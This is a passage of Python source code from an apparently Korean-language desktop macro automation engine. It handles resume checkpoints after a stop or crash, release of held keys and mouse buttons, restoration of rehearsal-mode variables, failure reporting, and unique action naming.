        """실행이 완전히 멈추는 순간(is_running True→False) 호출된다. "지금 전역 시퀀스의
        몇 번째 항목을 처리하던 중이었는지"를 저장해뒀다가, 다음에 "중단 지점부터 이어서
        시작"을 고르면 그 지점부터 다시 돈다.

        리허설은 실제 진행이 아니므로 재개 대상에서 제외한다. 사이클 순서 변경(ChangeOrder)이
        만든 임시 시퀀스 도중에 멈춘 경우도 제외한다 - 그 임시 순서의 인덱스는 원래 전역
        시퀀스의 인덱스와 대응되지 않아 정확히 복원할 수 없으므로, 잘못된 위치로 재개하느니
        차라리 기존 last_stop_point(있다면 더 이전의 안전한 지점)를 그대로 남겨두는 쪽을
        택한다."""
        if self.dry_run:
            return
        if getattr(self, '_current_state_is_temp', False):
            return
        idx = getattr(self, '_current_seq_item_index', None)
        if idx is None:
            return
        seq = self._get_sequence_to_run()
        if idx >= len(seq):
            return
        item = seq[idx]
        label = self._describe_sequence_item(item)
        point = {
            "sequence_item_index": idx,
            "global_run_count": getattr(self, "current_global_run_count", 0),
            "variables": dict(self.variables),
            "timestamp": time.time(),
            "label": label,
            # 어느 매크로의 자리인가 - 다른 매크로를 열거나 고친 뒤에는 이 자리를 쓰지 않는다
            # (예전엔 다른 매크로에서 '이어서'를 누르면 그 매크로의 앞 단계를 건너뛰고 남의 변수로 돌았다).
            "macro_name": self.macro_name or "",
            "structure": self._structure_fingerprint(),
        }
        done = False
        if isinstance(item, dict) and item.get("type", "cycle") == "cycle":
            frame = self._stop_frame
            # 이 항목을 5회 반복하는 중 몇 회를 끝냈나. 없으면 이어 할 때 1회부터 다시 돈다.
            item_runs = self._stop_item_runs
            item_mode = item.get("loop_mode", "once")
            if item_runs > 0:
                point["item_run_count"] = item_runs
                total = item.get("loop_count", 1) if item_mode == "count" else 1
                done = frame is None and (item_mode == "once" or item_mode == "count" and item_runs >= float(total))
                if not done:
                    point["label"] += (f" · {item_runs + 1}" + (f"/{total}" if item_mode == "count" else "")
                                       + ("회부터" if frame is None else "회"))
        else:
            frame = None
            point["item_type"] = "trigger"
            if self._trigger_item_acted:
                point["check_first"] = "trigger"        # 트리거가 부른 사이클의 어디까지 했는지는 남기지 않는다 - 사람이 고른다
        if frame is not None and frame.get("phase") == "done":
            # 액션은 마쳤고 뒤의 대기에서 정지했다: 그 액션을 또 하지 않고 다음 액션부터다. 마지막 액션이었으면 이 바퀴는 끝났다.
            after, finished = frame.get("next"), str(frame["step_name"] or "")[:80]
            frame = (dict(frame, step=after[0], pos=after[1], step_name=after[2], phase="before", runs=0, finished=finished)
                     if after else dict(frame, row=frame["row"] + 1, step=None, step_name=""))
        if frame is not None:
            # 바퀴 **안** 어느 단계에서 멈췄나(4차 점검 A4) - '보내기' 뒤 '확인'에서 멈췄는데 그 행을 처음부터 다시 하면
            # 또 보낸다. 이어서 할 때 '멈춘 단계부터'를 고를 수 있게 남긴다.
            if isinstance(frame["step"], int):
                point["step_a_idx"] = frame["step"]
                point["step_name"] = str(frame["step_name"] or "")[:80]
                self._describe_step_point(point, frame)
            # 그 사이클 안에서 몇 바퀴째였나(목록·횟수 반복). 예전엔 사이클 단위로만 기억해서 200행 중
            # 87행에서 멈추고 이어 하면 1~86행을 **또 입력**했다. 멈춘 바퀴는 처음부터 다시 한다.
            row, total = frame["row"], frame["total"]
            counted = frame["mode"] in ("for_each", "count")
            done = row > 0 and (row >= total if counted and total else frame["mode"] == "once")
            if row > 0:
                point["cycle_run_count"] = row
            if counted and not done:
                point["cycle_row"] = row     # 0부터 - '다음 행부터'에 쓴다
                if row > 0:
                    unit = "항목" if frame["mode"] == "for_each" else "회차"
                    point["label"] += f" · {row + 1}" + (f"/{total}" if total else "") + f"번째 {unit}부터"
        if done:
            point["label"] += " · 모두 실행한 뒤"
        if checkpoint:
            # 실행 중 진행 기록(앱이 꺼지는 경우 대비) - 그 바퀴의 어느 단계였는지는 정확하지 않으니 남기지 않는다.
            for key in self.STEP_POINT_KEYS:
                point.pop(key, None)
            point["interrupted"] = True
            if not done:
                point["label"] += " 처리 중"
                # 그 바퀴를 어디까지 했는지 모른다 - 화면이 사람에게 확인하고 고르게 한다.
                point["check_first"] = "crash"
            self._write_resume_point(point, checkpoint=True)
            return
        if point.get("step_done_name"):
            point["label"] += f" · '{point['step_done_name']}' 액션까지 완료"
        elif point.get("step_name"):
            point["label"] += f" · '{point['step_name']}' 액션에서 정지"
        self.last_stop_point = point
        self._write_resume_point(point)

    # ---- 액션을 두 번 하지 않게(2027-01-01) ----
    # 한 액션의 자리는 셋 중 하나다: before(아직 아무것도 내보내지 않음) → running(내보내기 시작함) → done(마치고 대기 중).
    #   before  → 이어서 하면 그 액션부터. done → 다음 액션부터. 둘 다 같은 일이 두 번 일어나지 않는다.
    #   running → 이미 전송됐는지 프로그램은 알 수 없다. step_unsure로 남겨 사람이 화면을 보고 고르게 한다.
    # 모르겠으면 언제나 running 쪽이다 - 말없이 두 번 하거나 말없이 빼먹지 않는다.
    STEP_POINT_KEYS = ("step_a_idx", "step_name", "step_pos", "step_runs", "step_exact", "step_unsure", "step_after", "step_done_name")
    # 입력을 _send_input으로만 내보내는 종류: 창·대상을 찾는 동안에는 아직 아무 일도 하지 않은 것이다.
    _STARTS_AT_INPUT = frozenset({"single", "right", "middle", "scroll_up", "scroll_down", "key_down", "multi", "record",
                                  "drag", "find_click"})

    @staticmethod
    def _changes_nothing(action):
        """다시 해도 같은 일이 두 번 일어나지 않는 액션(화면 읽기·창 기다리기·웹 읽기)."""
        kind, op = action.get("type"), action.get("op")
        if kind == "browser":
            from backend.app_browser import READ_ONLY_OPS
            return (op or "click") in READ_ONLY_OPS
        return (kind == "capture_value" or kind == "window_ctl" and (op or "focus") in ("wait", "focus")
                or kind == "process_ctl" and (op or "running") in ("running", "wait_exit"))

    def _step_moves(self, **change):
        """지금 액션의 자리를 고친다. 다른 스레드의 정지가 반쯤 고친 것을 보지 않게 통째로 갈아 끼운다."""
        frame = self._stop_frame
        if frame is not None and frame.get("step") is not None:
            self._stop_frame = dict(frame, **change)

    def _is_own_step(self, action):
        frame = self._stop_frame
        return (frame is not None and frame.get("action") is action and action is not None
                and not getattr(self, "_is_handling_trigger", False))

    def _step_acts(self):
        """지금 액션이 바깥에 무언가를 하기 **직전**에 부른다. 끼어든 감시(백그라운드 트리거)가 한 일은 이 액션의 일이 아니다."""
        frame = self._stop_frame
        if getattr(self, "_is_handling_trigger", False):
            return
        if frame is None:
            self._trigger_item_acted = True      # 전체 실행 순서에 넣은 트리거가 부른 사이클
        elif frame.get("phase") == "before":
            self._step_moves(phase="running")

    def _step_run_done(self, action):
        """액션 한 번을 마쳤다(뒤의 대기 앞에서 부른다). 반복 횟수가 남았으면 다음 번부터, 다 했으면 다음 액션부터."""
        frame = self._stop_frame
        if not self._is_own_step(action) or not self.is_running or frame.get("confirm") or frame.get("times") is None:
            return      # 성공 확인·시간 반복이 남아 있으면 끝났다고 하지 않는다
        runs = frame.get("runs", 0) + 1
        self._step_moves(runs=runs, phase="done" if runs >= frame["times"] else "before")

    def _describe_step_point(self, point, frame):
        point["step_exact"] = True          # 이 판부터 남긴다 - 없는 옛 파일은 마쳤는지 모르는 것으로 본다
        point["step_pos"] = frame.get("pos")
        runs, times, after = frame.get("runs", 0), frame.get("times"), frame.get("next")
        if runs:
            point["step_runs"] = runs
        if frame.get("finished"):
            point["step_done_name"] = frame["finished"]
        if frame.get("phase") != "running":
            return
        point["step_unsure"] = True
        if times is not None and runs + 1 < times:       # 5번 누르기의 3번째에서 정지 → 건너뛰면 4번째부터
            point["step_after"] = {"a_idx": frame["step"], "pos": frame.get("pos"), "runs": runs + 1, "name": point["step_name"]}
        elif after:
            point["step_after"] = {"a_idx": after[0], "pos": after[1], "runs": 0, "name": str(after[2] or "")[:80]}
        else:
            point["step_after"] = None                   # 마지막 액션 - 건너뛰면 다음 회차(없으면 다음 순서)

    # ---- 앱이 꺼져도 남는 멈춘 자리(4차 점검 A4) ----
    # 예전엔 멈춘 자리가 메모리에만 있어서, 밤새 200행을 넣다 Windows 업데이트 재부팅·정전·강제 종료로 앱이 꺼지면
    # 어디까지 했는지 알 길이 없었고 처음부터 다시 돌리면 중복 입력이 됐다. resume_point_path(서버가 정한다)에
    # 실행 중엔 진행 기록(throttle 1초, interrupted=True)을, 멈추면 멈춘 자리를 쓰고, 정상으로 끝나면 지운다.
    resume_point_path = None
    CHECKPOINT_MIN_SECONDS = 1.0

    def _write_resume_point(self, point, checkpoint=False):
        path = getattr(self, "resume_point_path", None)
        if not path or self.dry_run:
            return
        import json as _json
        tmp = path + ".tmp"
        try:
            with open(tmp, "w", encoding="utf-8") as handle:
                _json.dump(point, handle, ensure_ascii=False, default=str)
                handle.flush()
                os.fsync(handle.fileno())
            # 진행 기록을 다시 시도하는 사이 정지했으면 그만둔다 - 정지 쪽이 이 자리를 새로 쓰려고 기다린다.
            window_utils.retry_locked(
                lambda source, target: None if checkpoint and not self.is_running else os.replace(source, target), tmp, path)
        except Exception as exc:
            self._log_and_notify("정지한 위치를 파일에 저장하지 못했습니다", exc, once_key="resume_point_write")

    def _clear_resume_point(self):
        path = getattr(self, "resume_point_path", None)
        if path:
            try:
                os.remove(path)
            except OSError:
                pass

    def _pending_resume_frame(self, item):
        """아직 쓰지 않은 '이어서'의 자리 - 그 사이클이 시작하기 전(창을 기다리는 중)에 또 멈춰도 자리를 잃지 않게."""
        if not isinstance(item, dict) or item.get("type", "cycle") != "cycle":
            return None
        c_idx = self._reference_index(item.get("cycle_index", 0), len(self.cycles))
        if c_idx is None:
            return None
        resume = self._resume_cycle_run
        row = resume[1] if resume and resume[0] == c_idx else 0
        step = self._start_action_a_idx if self._start_action_cycle_index == c_idx else None
        if not row and step is None:
            return None
        return {"mode": self.cycles[c_idx].get("loop_mode", "once"), "row": row, "total": None,
                "step": step, "step_name": self._resume_step_name if step is not None else "",
                "phase": "before", **(self._resume_step_more if step is not None else {})}

    def _checkpoint_progress(self, force=False):
        """실행 중 진행 기록 - 행(바퀴)이 끝날 때·전체 실행 항목이 바뀔 때. 너무 잦지 않게 1초에 한 번까지."""
        if not getattr(self, "resume_point_path", None) or self.dry_run:
            return
        now = time.monotonic()
        if not force and now - getattr(self, "_last_checkpoint_at", 0.0) < self.CHECKPOINT_MIN_SECONDS:
            return
        self._last_checkpoint_at = now
        try:
            with self._stop_point_lock:
                # 이미 멈췄으면 쓰지 않는다 - 멈춘 자리 파일을 '앱이 꺼진 실행'의 진행 기록으로 덮어썼다.
                if self.is_running:
                    self._capture_stop_point(checkpoint=True)
        except Exception:
            pass

    def load_resume_point(self):
        """앱을 켤 때: 지난번에 남은 멈춘 자리를 읽어 last_stop_point로(같은 매크로·같은 구조일 때만 쓰인다 - valid_stop_point).
        돌려주는 값: 그 자리(앱이 꺼져 끝나지 못한 실행이면 interrupted=True) 또는 None."""
        path = getattr(self, "resume_point_path", None)
        if not path or not os.path.isfile(path):
            return None
        import json as _json
        try:
            with open(path, encoding="utf-8") as handle:
                point = _json.load(handle)
        except Exception:
            return None
        if not isinstance(point, dict) or "sequence_item_index" not in point:
            return None
        if "step_a_idx" in point and not point.get("step_exact"):
            point["step_unsure"] = True         # 예전 판이 남긴 자리: 그 액션을 마치고 대기하던 중이었는지 모른다
        if point.get("interrupted") and "check_first" not in point and str(point.get("label") or "").endswith("처리 중"):
            point["check_first"] = "crash"
        self.last_stop_point = point
        return point

    def _structure_fingerprint(self):
        """매크로 **구조**의 지문 - 변수의 지금 값은 뺀다(멈춘 뒤 값만 손으로 고치고 이어 할 수 있게)."""
        import json as _json, hashlib as _hashlib
        try:
            data = dict(self.macro_data_dict())
            data.pop("variables", None)
            data.pop("current_cycle_idx", None)
            # ▶를 누르면 먼저 뜨는 실행 설정(플로팅 바·조금씩 다르게·마우스 잡으면 멈추기·비켜 주기·다음부터 묻지 않음)도 뺀다 -
            # 줄 번호와 상관없는데, 넣어 두면 이어서 시작하려다 그 창에서 하나만 바꿔도 멈춘 자리가 버려져 확인창 없이 처음부터
            # 돌았다(r26 2026-11-28 실측: confirmRunOptions → settings/global → last_stop_point 사라짐).
            for key in RUN_BEHAVIOR_KEYS + ("run_overrides",):
                data.pop(key, None)
            blob = _json.dumps(data, sort_keys=True, ensure_ascii=False, default=str)
        except Exception:
            return None
        return _hashlib.sha1(blob.encode("utf-8", "replace")).hexdigest()

    def valid_stop_point(self):
        """지금 열린 매크로에 그대로 쓸 수 있는 멈춘 자리, 아니면 None. 멈춘 뒤 다른 매크로를 열었거나
        구조를 고쳤으면(버전 되돌리기·복구 적용·스크립트 적용 포함) 그 자리의 번호가 다른 것을 가리킨다."""
        point = self.last_stop_point
        if not point:
            return None
        if point.get("macro_name", None) != (self.macro_name or "") \
                or point.get("structure") != self._structure_fingerprint():
            return None
        return point

    def _complete_run(self, message):
        """Mark an expected count/duration completion without creating a resume checkpoint."""
        self._normal_completion = True
        self.last_stop_point = None
        self.stop_note = ""             # '이 사이클까지 하고 정지'를 정해 둔 사이 설정한 횟수·시간을 다 채웠다
        self.is_running = False
        # 다 돈 것을 '정지했습니다'라고 하면 사용자는 멈춘 줄 안다. 리허설은 더구나 아무것도 누르지 않았다는 것을
        # 말해 준다(2026-11-07 실제 화면 - 예제 리허설이 '정지했습니다'로 끝났다).
        if getattr(self, "dry_run", False):
            message = "🔍 리허설을 마쳤습니다(실제로 누르거나 입력하지 않았습니다)."
        elif str(message).startswith("정지했습니다 ("):
            message = "끝까지 실행됐습니다 (" + str(message)[len("정지했습니다 ("):]
        if self.update_status:
            self.update_status(message)

    def _press_replay_key(self, key, bg=None):
        if not key:
            return
        if not bg:
            self._guard_bound_input()
        note_injected_keys(key)
        if not bg and window_utils.is_hangul_toggle_key(key):
            # 녹화한 한/영(한국어 자판의 오른쪽 Alt)을 그대로 보내면 Alt로 들어가 한/영이 안 바뀐다 - 한/영 전용 키로.
            # 눌린 채로 두는 키가 아니라 떼기(_release_replay_key)는 할 일이 없다.
            self._send_input(window_utils.tap_hangul_key)
            return
        code = replay_key_code(key)
        self._send_input(keyboard.press, code)
        with self._held_input_lock:
            self._held_keys.add(key)
            self._held_key_codes[key] = code        # 뗄 때는 Shift가 이미 떼어졌을 수 있다 - 누른 그 키를 뗀다

    def _release_replay_key(self, key):
        if not key:
            return
        with self._held_input_lock:
            held = key in self._held_keys
        if not held and window_utils.is_hangul_toggle_key(key):
            return                       # 누를 때 한/영 전용 키로 이미 눌렀다 뗐다
        try:
            keyboard.release(self._held_key_codes.get(key, key))
        finally:
            with self._held_input_lock:
                self._held_keys.discard(key)
                self._held_key_codes.pop(key, None)

    @contextmanager
    def _holding_button(self, button="left"):
        """마우스 버튼을 누른 채인 구간. 끝나면(정지·오류 포함) 반드시 놓는다 - 모서리 비상 정지가 걸려 있어도."""
        with self._held_input_lock:
            self._held_buttons[button] = self._held_buttons.get(button, 0) + 1
        try:
            yield
        finally:
            with self._held_input_lock:
                left = self._held_buttons.get(button, 1) - 1
                if left > 0:
                    self._held_buttons[button] = left
                else:
                    self._held_buttons.pop(button, None)
            self._mouse_up_safely(button)
        # 누른 동안 미뤄 둔 백그라운드 트리거를 놓은 **직후에** 처리한다.
        if not self._held_buttons:
            self._check_and_handle_trigger()

    _MOUSE_UP_FLAGS = {"left": 0x0004, "right": 0x0010, "middle": 0x0040}

    def _mouse_up_safely(self, button="left", x=None, y=None):
        """버튼을 놓는다. pyautogui.mouseUp은 놓기 **전에** 모서리 비상 정지 검사를 해서, 커서가 모서리에 있으면
        예외만 나고 버튼은 눌린 채 남았다(다음 마우스 이동이 끌기가 된다). 그때는 Windows에 직접 놓으라고 보낸다."""
        try:
            if x is None:
                pyautogui.mouseUp(button=button)
            else:
                pyautogui.mouseUp(x, y, button=button)
            return
        except Exception:
            pass
        try:
            import ctypes
            ctypes.windll.user32.mouse_event(self._MOUSE_UP_FLAGS.get(button, 0x0004), 0, 0, 0, 0)
        except Exception as exc:
            self._log_and_notify(f"마우스 '{button}' 버튼을 놓지 못했습니다", exc, once_key=f"mouse_up_{button}")

    def _release_held_inputs(self):
        """Release keys whose matching recorded key-up was skipped by stop/error."""
        with self._held_input_lock:
            buttons = list(self._held_buttons)
            self._held_buttons.clear()
        for button in buttons:
            self._mouse_up_safely(button)
        with self._held_input_lock:
            keys = list(self._held_keys)
            self._held_keys.clear()
            codes, self._held_key_codes = self._held_key_codes, {}
        for key in keys:
            try:
                keyboard.release(codes.get(key, key))
            except Exception as e:
                self._log_and_notify(
                    f"종료 정리 중 눌린 키 '{key}' 해제 실패", e,
                    once_key=f"release_key_{key}")

    def _finalize_started_run(self):
        """Run once for every started macro, regardless of how its worker exits."""
        with self._run_finalize_lock:
            if self._run_finalized:
                return False
            self._run_finalized = True

        self._condition_stop_event.set()
        self.pending_stop_level = None
        self.triggered_condition = None
        self.is_paused = False
        self._paused_since = 0.0
        self._paused_since_mono = 0.0
        self._pause_gate.set()
        self.step_mode = False
        self.step_gate.set()
        self._agent_decision_event.set()
        self._release_held_inputs()
        self._restore_user_clipboard()
        self._close_browser_connection()
        if self._retain_dry_run_variable_outputs:
            # AgentRuntime owns an isolated engine and reads rehearsal output variables after the
            # worker exits. It has no user's editable state to protect, so keep the simulated
            # result long enough for that collector while dropping the persistence projection.
            self._dry_run_variable_originals = None
            self._dry_run_variable_outputs = {}
            self._retain_dry_run_variable_outputs = False
        else:
            self._restore_dry_run_variables()
        self.dry_run = False

        if self.overlay_hide_callback:
            try:
                self.overlay_hide_callback()
            except Exception as e:
                self._log_and_notify("실행 오버레이 종료 중 오류", e)
        if getattr(self, 'on_stop_callback', None):
            self.stop_already_shown = bool(getattr(self, "_stop_shown_early", False))
            try:
                self.on_stop_callback()
            except Exception as e:
                self._log_and_notify("정지 콜백 실행 중 오류", e)
            finally:
                self.stop_already_shown = False
        return True

    def _remember_dry_run_variable_output(self, name):
        """Mark the latest value written by rehearsal logic, not by a user edit."""
        if self._dry_run_variable_originals is not None:
            self._dry_run_variable_outputs[name] = self.variables.get(name)

    def preserve_variable_edit_during_dry_run(self, name):
        """Keep a variable-tab edit even when rehearsal later restores simulated values."""
        if self._dry_run_variable_originals is not None:
            self._dry_run_variable_outputs.pop(name, None)

    def _variables_for_persistence(self):
        """Return variables with live rehearsal-only writes projected back to their real values."""
        originals = self._dry_run_variable_originals
        if originals is None:
            return self.variables
        projected = dict(self.variables)
        missing = object()
        for name, simulated in self._dry_run_variable_outputs.items():
            if projected.get(name, missing) != simulated:
                continue
            if name in originals:
                projected[name] = originals[name]
            else:
                projected.pop(name, None)
        return projected

    def _restore_dry_run_variables(self):
        """Discard only values still owned by rehearsal; retain later user edits."""
        originals = self._dry_run_variable_originals
        if originals is None:
            return
        missing = object()
        for name, simulated in self._dry_run_variable_outputs.items():
            if self.variables.get(name, missing) != simulated:
                continue
            if name in originals:
                self.variables[name] = originals[name]
            else:
                self.variables.pop(name, None)
        self._dry_run_variable_originals = None
        self._dry_run_variable_outputs = {}

    def _log_and_notify(self, context, exc, once_key=None):
        """Log a failure that would otherwise be swallowed by a bare `except: pass`, and surface
        it to the UI via the update_status callback when possible (see ROADMAP.md P0-4: overlay
        init, hook registration, and WebSocket send failures used to fail completely silently -
        especially bad since most of this runs inside keyboard-hook/background threads where a
        print() to console is invisible in the packaged app).

        `once_key` de-duplicates noisy repeated failures (e.g. an overlay update called every
        action tick) so the user gets a single notification instead of a flood.
        """
        print(f"[Ornel] {context}: {exc}")
        if once_key:
            seen = getattr(self, "_notified_once_keys", None)
            if seen is None:
                seen = set()
                self._notified_once_keys = seen
            if once_key in seen:
                return
            seen.add(once_key)
        if getattr(self, "update_status", None):
            try:
                self.update_status(f"⚠️ {context}: {exc}")
            except Exception:
                pass

    # ── 실행 결과는 사실대로(3차) ─────────────────────────────────────
    # 상태줄은 몇 초 만에 다음 줄에 밀려 사라진다. 예전엔 '프로그램 실행 실패'·'닫을 창을 찾지 못함'·'계산 실패'
    # 같은 것이 상태줄 한 줄로만 지나가고 실행은 '끝까지 돎'으로 남았다(일지·알림·AI 결과·명령줄 종료 코드 모두).
    # 사용자 단계가 할 일을 못 했으면 _step_failed, 설정이 잘못돼 다른 값으로 돌았으면 _warn_step을 쓴다.
    # 그 밖의 _log_and_notify(화면 표시·훅·전송 같은 뒤편 일)는 tests/test_run_result_truth.py의 목록에만 있을 수 있다.

    def _step_failed(self, action, context, exc, once_key=None):
        """단계가 할 일을 못 했다 - 상태줄에 알리고, 실패로 기록하고, 그 액션의 '실패하면'을 따른다.

        '실패하면' 칸이 없는 액션은 예전처럼 다음 단계로 간다(흐름은 그대로) - 다만 실행 끝의 '확인할 것'·일지·
        알림·AI 결과에 '실패했지만 계속 간 단계'로 남는다. '멈추기'로 정해 두면 여기서 멈춘다."""
        action = action if isinstance(action, dict) else (self._current_step or {})
        self._log_and_notify(context, exc, once_key=once_key)
        why = f"{context}: {exc}" if str(exc or "").strip() else str(context)
        kind = f"{action.get('type') or action.get('action_type') or 'step'}_failed"
        choice = self._on_error_choice(action, why)
        self._record_failure(kind, str(context), detail=str(exc or ""), mark=[action.get("name"), once_key],
                             outcome=self.ON_ERROR_OUTCOME.get(choice, "계속 진행"), action=action)
        self._after_on_error(choice)

    def _warn_step(self, context, exc, once_key=None):
        """설정이 잘못돼 기본값으로 돌았거나, 조건이 제대로 볼 수 없는 상태다 - 상태줄에 알리고 실행 중이면
        실행 끝의 '확인할 것'에 경고로 남긴다. 같은 once_key는 한 실행에 한 번만 센다(조건은 1초에 여러 번 본다)."""
        first = True
        if once_key:
            first = once_key not in (getattr(self, "_notified_once_keys", None) or set())
        self._log_and_notify(context, exc, once_key=once_key)
        if first and getattr(self, "is_running", False):
            self._note_run_issue("warn", "setting_problem", str(context), action=self._current_step)

    def _warn_if_korean_unreadable(self, texts, where):
        """한글을 찾거나 읽으려는데 이 PC가 못 읽으면 **실행마다 한 번** 상태줄로 알린다.
        조건은 폴링마다 불리므로 한 번만 알려야 도배가 안 된다. 원인이 PC 전체의 설정이라
        조건마다 따로 알릴 필요도 없다. 돌려주는 값: 알린 이유(없으면 None)."""
        problem = korean_ocr_problem(texts)
        if problem:
            self._warn_step(where, problem, once_key="ocr_korean_unreadable")
        return problem

    # Compiled lazily (by _ensure_action_name_cache) and shared across instances/calls so
    # _register_action_name's hot path (called once per action created) never has to recompile it.
    _ACTION_NUMBERED_NAME_RE = None

    def invalidate_action_name_cache(self):
        """Call after renaming an action's `name` field through any path other than
        _get_unique_action_name (currently only backend/server.py's /api/action/edit rename
        handler) - that path doesn't change len(self.actions), so the size-based self-heal check
        in _ensure_action_name_cache wouldn't otherwise notice the rename happened."""
        self._action_name_cache = None

    def _ensure_action_name_cache(self):
        """(Re)builds the O(1) name-lookup cache used by _get_unique_action_name if it's missing
        or out of sync. Staleness is detected via a simple size comparison (rebuilt whenever
        len(self.actions) has changed since the last build) rather than comparing set contents,
        since not every action necessarily has a name - that covers every add/delete anywhere
        (load_from_file, undo/redo, clear_all, split_record_action, ...) with one cheap check."""
        if self._action_name_cache is not None and self._action_name_cache_size == len(self.actions):
            return
        import re
        if MacroEngine._ACTION_NUMBERED_NAME_RE is None:
            MacroEngine._ACTION_NUMBERED_NAME_RE = re.compile(r"^(.*) (\d+)$")
        names = set()
        numbered_prefixes = set()
        for action in self.actions.values():
            name = action.get("name")
            if not name:
                continue
            names.add(name)
            m = MacroEngine._ACTION_NUMBERED_NAME_RE.match(name)
            if m:
                numbered_prefixes.add(m.group(1))
        self._action_name_cache = names
        self._action_numbered_cache = numbered_prefixes
        self._action_name_cache_size = len(self.actions)
        self._action_name_counter_cursor = {}  # reset - _next_available_suffix self-corrects lazily

    def _next_available_suffix(self, base_name, names):
        """Returns the next unused `{base_name} N` counter (N >= 1), remembering where it left off
        per base_name (self._action_name_counter_cursor) so a run of many same-named actions
        doesn't re-scan counters 1..N-1 from scratch every time - without this, an O(1) `in names`
        check per counter still added up to O(k) per new action (always restarting the search at
        1), i.e. still O(n^2) total for n same-named actions (measured: ~1.6ms/action by n=8000,
        growing). A stale cursor (right after a cache rebuild, or if a lower number was freed by a
        deletion) only costs a few extra iterations to catch up, or skips reusing a freed gap -
        never a collision, since whatever counter it lands on is re-verified against `names`."""
        counter = self._action_name_counter_cursor.get(base_name, 1)
        while f"{base_name} {counter}" in names:
            counter += 1
        self._action_name_counter_cursor[base_name] = counter + 1
        return counter

    def _register_action_name(self, name, is_new=True):
        """is_new=True means this name is about to be attached to an action the caller is about
        to INSERT into self.actions (so the cache's size bookkeeping should anticipate len()
        growing by one) - False means it's replacing the name on an action that's already in
        self.actions (a pure rename, e.g. split_record_action's helpers renaming an action
        _create_action_entry itself just inserted), which doesn't change the count at all."""
        self._action_name_cache.add(name)
        m = MacroEngine._ACTION_NUMBERED_NAME_RE.match(name)
        if m:
            self._action_numbered_cache.add(m.group(1))
        if is_new:
            self._action_name_cache_size += 1

    def _get_unique_action_name(self, base_name, is_new_action=True):
        # Cached name-set lookups (see _ensure_action_name_cache) so a run of many actions sharing
        # one base_name (e.g. repeatedly capturing "좌클릭" without renaming) stays O(1) per
        # collision check instead of re-scanning the whole action pool every single call - at 800
        # same-named actions the old list-based scan alone took ~2.5s, growing cubically from
        # there (confirmed by profiling: the pattern-match scan ran O(n) times per call).
        # `is_new_action` must be False when the caller is renaming an action that's already in
        # self.actions rather than about to insert a new one - see _register_action_name.
        self._ensure_action_name_cache()
        names = self._action_name_cache

        if base_name not in names and base_name not in self._action_numbered_cache:
            self._register_action_name(base_name, is_new=is_new_action)
            return base_name

        if base_name in names:
            # Normally at most one action is named exactly base_name (the historical "first one
            # stays bare until a second collides" rule), but handle more defensively - e.g. two
            # actions independently renamed to the same literal string via /api/action/edit.
            # This always renames an action that's already in self.actions, hence is_new=False.
            exact_matches = [a for a in self.actions.values() if a.get("name") == base_name]
            for item in exact_matches:
                counter = self._next_available_suffix(base_name, names)
                new_name_for_old = f"{base_name} {counter}"
                item["name"] = new_name_for_old
                self._register_action_name(new_name_for_old, is_new=False)
            names.discard(base_name)

        counter = self._next_available_suffix(base_name, names)
        new_name = f"{base_name} {counter}"
        self._register_action_name(new_name, is_new=is_new_action)
        return new_name

    # NOTE: set_hotkeys() was removed here (ROADMAP.md P1-2) - it was never called anywhere.
    # backend/server.py's startup_event() registers f8/f9/f10 hotkeys directly via
    # keyboard.add_hotkey() instead, and there was no F11/F12 UI or documentation for the
    # minimize/hide callbacks this method used to wire up.

    def _make_cycle_step(self, action_id):
        """Build the step-dict format used inside cycle["actions"] (see ROADMAP.md P0-1).
        This is the single source of truth for that shape - /api/cycle/action/add in
        backend/server.py mirrors it and should be kept in sync if it changes."""
        return {
            "action_id": action_id,
            "interval": self.interval,
            "interval_unit": "s",
            "interval_mode": "fixed",
            "interval_min": 0.5,
            "interval_max": 2.0,
            "interval_min_unit": "s",
            "interval_max_unit": "s",
            "loop_mode": "count",
            "loop_count": 1,
            "loop_duration": 60.0,
            "loop_duration_unit": "s"
        }

    def _append_action_to_current_cycle(self, action_id):
        """Append an existing action id to the currently-selected cycle's step list.
        Always uses cyc.setdefault("actions", []) - never assumes the key exists, since
        cycles created via /api/cycle/add or loaded from a save file only have "actions"."""
        if 0 <= self.current_cycle_idx < len(self.cycles):
            steps = self.cycles[self.current_cycle_idx].setdefault("actions", [])
            steps.append(self._make_cycle_step(action_id))
            return True
        return False

    def clear_actions(self):
        with self.lock:
            if 0 <= self.current_cycle_idx < len(self.cycles):
                self.cycles[self.current_cycle_idx].setdefault("actions", []).clear()

    def undo_last_action(self):
        with self.lock:
            if 0 <= self.current_cycle_idx < len(self.cycles):
                steps = self.cycles[self.current_cycle_idx].setdefault("actions", [])
                if steps:
                    popped = steps.pop()
                    return popped.get("action_id") if isinstance(popped, dict) else popped
            return None

    def _create_action_entry(self, action_type, coords, coord_space="absolute"):
        """Creates a new action in the pool and returns its id. Does not attach it to
        any cycle - callers decide where it goes (current cycle, a specific cycle, etc.).

        coord_space="relative"일 때만 액션에 coord_space 키를 쓴다 - 키가 없으면 절대 좌표
        (기존 동작 그대로)라서, 창 바인딩을 쓰지 않는 매크로의 저장 파일은 바이트 하나
        달라지지 않는다."""
        import uuid
        aid = str(uuid.uuid4())
        default_name = DEFAULT_ACTION_NAMES.get(action_type, action_type.upper())
        unique_name = self._get_unique_action_name(default_name)

        action = {
            "id": aid,
            "name": unique_name,
            "type": action_type,
            "coords": coords,
            "interval": self.interval,
            "interval_unit": "초",
            "loop_mode": "once",
            "loop_count": 1,
            "loop_duration": 1.0,
            "loop_duration_unit": "초"
        }
        if coord_space == "relative":
            action["coord_space"] = "relative"

        if action_type == "multi":
            action["intervals"] = [self.interval] * len(coords)
            action["interval_units"] = ["초"] * len(coords)
            action["buttons"] = ["left"] * len(coords)
            action["keys"] = [""] * len(coords)
            action["durations"] = [100.0] * len(coords)
            action["paths"] = [None] * len(coords)

        self.actions[aid] = action
        self.action_order.append(aid)
        return aid

    def should_place_new_action(self):
        """홈의 '새 액션을 사이클에 넣기'(이번 실행만, 기본 켬). 끄면 새 액션은 액션 탭에만 생긴다 - 트리거·재시도에서만
        부를 액션이 실행 순서에도 끼지 않게. 블록 모드처럼 자리를 정해 넣는 길(add_action_to_cycle)은 보지 않는다."""
        return getattr(self, "place_new_actions", True) is not False

    def add_action(self, action_type, coords, coord_space="absolute"):
        with self.lock:
            if not (0 <= self.current_cycle_idx < len(self.cycles)):
                return None
            aid = self._create_action_entry(action_type, coords, coord_space)
            if self.should_place_new_action():
                self._append_action_to_current_cycle(aid)
            return aid

    def add_action_to_cycle(self, action_type, coords, cycle_index):
        """Like add_action(), but appends the new action to a specific cycle instead of
        the currently-selected one. Used by block mode, where "which cycle" comes from
        the block workspace structure rather than a global current_cycle_idx selection."""
